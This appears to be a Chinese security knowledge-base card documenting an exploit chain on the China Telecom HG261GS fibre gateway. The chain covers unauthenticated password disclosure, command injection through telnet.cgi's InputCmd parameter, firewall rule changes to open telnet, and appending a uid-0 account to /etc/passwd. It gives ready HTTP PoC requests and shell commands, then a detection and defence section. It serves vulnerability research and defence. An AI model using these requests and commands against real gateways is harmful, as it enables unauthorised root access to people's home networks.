---
id: iot-hg261gs-telnet-cgi-inputcmd-command-injection-root-telnet
title: 天翼网关 HG261GS：baseinfoSet.cgi 明文密码泄露 + telnet.cgi InputCmd 命令执行，经 telnetenable.cgi/iptables/passwd 获得 root telnet
type: scenario
domain: iot
path: iot
technique: hg261gs-telnet-cgi-inputcmd-command-injection-telnet-root
tags:
- iot
- router
- gateway
- ont
- cgi
- command-injection
- info-disclosure
- telnet
- iptables
- persistence
- linux
- busybox
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V949
  verified_at: '2026-11-18T03:54:36+08:00'
  notes: 已对照原文与 10 张图片核对：图01 baseinfoSet.cgi 输出 telecomadmin/useradmin 与数字编码密码（字母 ASCII+4、数字 ASCII 编码），图02 电信 GPON E8-C 后台，图03 telnet.js 载入 submit.cgi，图04 InputCmd=ls 返回 {"RETURN":{"success":true}}，图05 submit.cgi textarea 回显 ls 目录，图06 find / -name *cgi* 定位 /rom/fhshell/web/web_gui/cgi-bin/telnetenable.cgi（路径与卡一致），图07 脚本逻辑 if TELNETENABLE==1 且 NSM_TELNET_ENABLE==0 时 telnetd -p 23、else 分支 killall telnetd，与卡内描述逐行一致，图08 iptables INPUT 链 ACCEPT tcp dpt:telnet，图09 telnet login 提示，图10 /var/WEB-GUI root shell。echo test:advwtv/9yU5yQ:0:0:User_like_root:/root:/bin/bash >>/etc/passwd 与原文一致。原文未给固件版本、无 CVE，affected_versions/cve 留空正确；telnet.cgi 是否校验会话原文未验证，卡内已注明。dedup 候选中 Tenda AC15、Arcadyan、WayOS、D-Link 等均为不同设备，非同链。
url: /docs/iot/iot-hg261gs-telnet-cgi-inputcmd-command-injection-root-telnet/
draft: false
kb_aliases:
- 天翼安全网关渗透
- HG261GS 命令执行
- telnet.cgi InputCmd
- baseinfoSet.cgi 密码泄露
- telnetenable.cgi 开启 telnet
- 光猫添加 root 用户
---

## 一句话结论

天翼网关 HG261GS（中国电信 GPON 光猫）的 `cgi-bin/baseinfoSet.cgi` 未授权返回工程账号与编码后的密码，按其“字母取 ASCII+4、数字取 ASCII 码”的编码逆推即可登录 Web 管理；后台 `cgi-bin/telnet.cgi` 的 `InputCmd` 参数直接进入系统命令执行，结果可从 `cgi-bin/telnet_output.log` 或 `cgi-bin/submit.cgi` 读取。攻击者据此搜索到 `telnetenable.cgi` 的开启逻辑启动 `telnetd -p 23`，删除 iptables INPUT 链中拦截 23 端口的规则并放行，再向 `/etc/passwd` 追加 uid=0 用户，最终以 root 身份 telnet 登录网关。

## 原理

- **密码泄露与弱编码**：`/cgi-bin/baseinfoSet.cgi` 直接以类似 JSON 的形式输出 `baseinfoSet_TELECOMACCOUNT`（如 telecomadmin）、`baseinfoSet_TELECOMPASSWORD`、`baseinfoSet_USERACCOUNT`、`baseinfoSet_USERPASSWORD`。密码值是按字符编码后的十进制串：字母取其 ASCII 码 +4、数字取其 ASCII 码。按该规则逆推即得工程账号明文密码，可直接登录 Web 后台。
- **命令执行 CGI**：`/cgi-bin/telnet.cgi` 接收 POST 参数 `InputCmd`，服务端把其值交给系统执行（返回 `{"RETURN":{"success":true}}`）。把命令输出写到/追加到可读文件（该 CGI 自带 `telnet_output.log`），或通过 `submit.cgi` 页面读取命令回显：前端 `telnet.js` 中有 `$("#panel_content").load("./cgi-bin/submit.cgi", ...)` 的逻辑，GET `/cgi-bin/submit.cgi` 即可看到 textarea 中的命令输出。实测 `InputCmd=ls` 可在 submit.cgi 看到目录列表，`find / -name "*cgi*"` 可列出全部 CGI 路径。
- **开启 telnet 的脚本**：在 `/rom/fhshell/web/web_gui/cgi-bin/telnetenable.cgi`（同时出现在 Web 目录 `/var/WEB-GUI/cgi-bin/`）中读到条件逻辑：`TELNETENABLE == "1"` 且 `NSM_TELNET_ENABLE == "0"` 时执行 `telnetd -p 23`，否则在 `NSM_TELNET_ENABLE == "0"` 时 `killall telnetd`。按此条件触发该 CGI（或直接通过 InputCmd 执行等价命令）即可在 23 端口启动 telnetd。
- **防火墙拦截与放行**：设备用 iptables 过滤入站，INPUT 链存在针对 tcp 23 的 DROP 规则；仅启动 telnetd 仍无法连接。需要先定位并删除对应规则（如 `iptables -D INPUT 3` 按行号删除），再添加允许 tcp/23 的 ACCEPT 规则。
- **root 持久化**：设备为 BusyBox/Linux，可写 `/etc/passwd`。直接追加 `test:advwtv/9yU5yQ:0:0:User_like_root:/root:/bin/bash`（DES crypt 哈希对应密码 password@123，uid/gid 均为 0）即新增一个 root 级账号，telnet 用该账号登录后得到 `#` root shell。收尾用 `killall telnetd` 关闭服务，避免光猫拨号获得公网地址后 23 端口暴露在公网。

## 触发条件

- 目标为中国电信天翼网关 HG261GS（GPON 上行 E8-C 终端，使用 fhshell/web_gui 一套 CGI）。
- 攻击者可访问网关 Web 管理面（通常在 LAN 侧；设备若开放远程管理则可从公网触达）。
- `baseinfoSet.cgi` 可未授权读取；工程账号可登录 Web 后台（原文以此为前提调用命令执行 CGI，`telnet.cgi` 是否额外校验会话原文未单独验证）。
- 系统内存在 `telnetenable.cgi`，且攻击者能修改 iptables 规则、写 `/etc/passwd`（命令执行权限足够）。

## 利用步骤

1. 访问 `http://<gateway>/cgi-bin/baseinfoSet.cgi`，读取 `TELECOMACCOUNT`/`TELECOMPASSWORD` 编码值；按字母 ASCII-4、数字取 ASCII 的规则还原密码，登录 Web 后台。
2. 验证命令执行：

   ```http
   POST /cgi-bin/telnet.cgi HTTP/1.1
   Content-Type: application/x-www-form-urlencoded

   InputCmd=ls
   ```

   响应 `{"RETURN": {"success": true}}`；再 GET `http://<gateway>/cgi-bin/submit.cgi`（或 `telnet_output.log`）查看 ls 结果。
3. 搜索 CGI 清单定位 telnet 开关：`InputCmd=find / -name "*cgi*"`，在输出中找到 `/rom/fhshell/web/web_gui/cgi-bin/telnetenable.cgi`；用 `InputCmd=cat /rom/.../telnetenable.cgi` 读取开启条件（TELNETENABLE=1 时启动 `telnetd -p 23`）。
4. 触发 telnetenable.cgi 启动 telnetd（按其参数条件调用；或直接用 InputCmd 执行等价启动命令）。
5. 放行防火墙：查看 `iptables -L INPUT -n --line-numbers`，删除拦截 tcp/23 的规则（如 `iptables -D INPUT 3`），添加 `ACCEPT tcp dpt:23`；完成后确认 `telnet <gateway>` 出现 `login:`。
6. 添加 root 用户并登录：

   ```text
   echo "test:advwtv/9yU5yQ:0:0:User_like_root:/root:/bin/bash" >> /etc/passwd
   ```

   用 `test` / `password@123` telnet 登录，得到 root shell（提示符如 `/var/WEB-GUI #`）。
7. 收尾关闭 telnet：`killall telnetd >/dev/null 2>&1`，并酌情恢复 iptables 规则，避免公网暴露。

## PoC

```http
# 1) 密码泄露（未授权可读）
GET /cgi-bin/baseinfoSet.cgi HTTP/1.1
Host: <gateway>

# 2) 命令执行
POST /cgi-bin/telnet.cgi HTTP/1.1
Host: <gateway>
Content-Type: application/x-www-form-urlencoded

InputCmd=find / -name "*cgi*"

# 3) 命令回显
GET /cgi-bin/submit.cgi HTTP/1.1
Host: <gateway>
```

```text
# 4) 开启并放行 telnet（先按 telnetenable.cgi 条件启动 telnetd）
iptables -D INPUT <拦截 23 的行号>
iptables -I INPUT -p tcp --dport 23 -j ACCEPT

# 5) 添加 root 级用户（密码 password@123 的 DES crypt）
echo "test:advwtv/9yU5yQ:0:0:User_like_root:/root:/bin/bash" >> /etc/passwd

# 6) telnet <gateway>，test/password@123 登录
```

## 变体与关联

- **口令解码变体**：不同固件/省公司版本对 `*PASSWORD` 字段的编码可能不同（有的直接明文、有的 base64），可用同类信息泄露点先取密文再按厂商编码规则还原。
- **命令执行变体**：同类 CGI（telnet.cgi/upload.cgi/ping 等）都可能把参数拼进 system/shell；本设备上 `telnet_output.log` 与 `submit.cgi` 是天然的“无回显转有回显”通道。
- **提权变体**：BusyBox 设备若 `/etc/passwd` 可写，追加 uid=0 用户是最直接的持久化；也可写 `/etc/shadow` 或启动 telnetd 时带 `-l /bin/sh`。
- **同类 IoT 网关 CGI 命令注入**：见 [[iot-dlink-dir820l-ping-ccp-ping-addr-command-injection]]、[[iot-totolink-boafrm-formsyscmd-syscmd-command-injection]]、[[iot-cisco-rv34x-upload-cgi-fileparam-command-injection-cve-2020-3451]]、[[iot-jhttpd-proxy-client-asp-proxy-srv-command-injection]]。
- **同品牌家族利用**：Arcadyan 固件（同为电信光猫常见方案）存在路径穿越 + 开启 telnetd 的链：[[iot-arcadyan-cve-2021-20090-bypass-list-traversal-httoken-telnetd]]。

## 检测与防御

- **检测（设备/流量）**：访问 `/cgi-bin/baseinfoSet.cgi`、`/cgi-bin/telnet.cgi`、`/cgi-bin/submit.cgi` 的异常请求；`InputCmd` 参数中出现 `find`、`cat`、`iptables`、`echo`、`/etc/passwd` 等；随后出现 23 端口登录与新账号；`/etc/passwd` 文件被修改；iptables 规则被删除/新增。
- **检测（主机）**：`telnet_output.log` 出现系统命令记录；`telnetd` 进程被拉起；Web 目录下的异常访问日志（submit.cgi 频繁被拉取）。
- **防御**：升级/更换固件并关闭不必要的 Web 管理暴露（仅 LAN 或 TR-069 受控管理）；`baseinfoSet.cgi` 等接口需鉴权且不返回明文/可逆编码密码；CGI 参数白名单、禁止拼接 shell；`/etc/passwd` 只读或完整性监控；默认关闭 telnetd，且防火墙默认拒绝 23 入站；运营商侧不要将管理端口映射到公网。
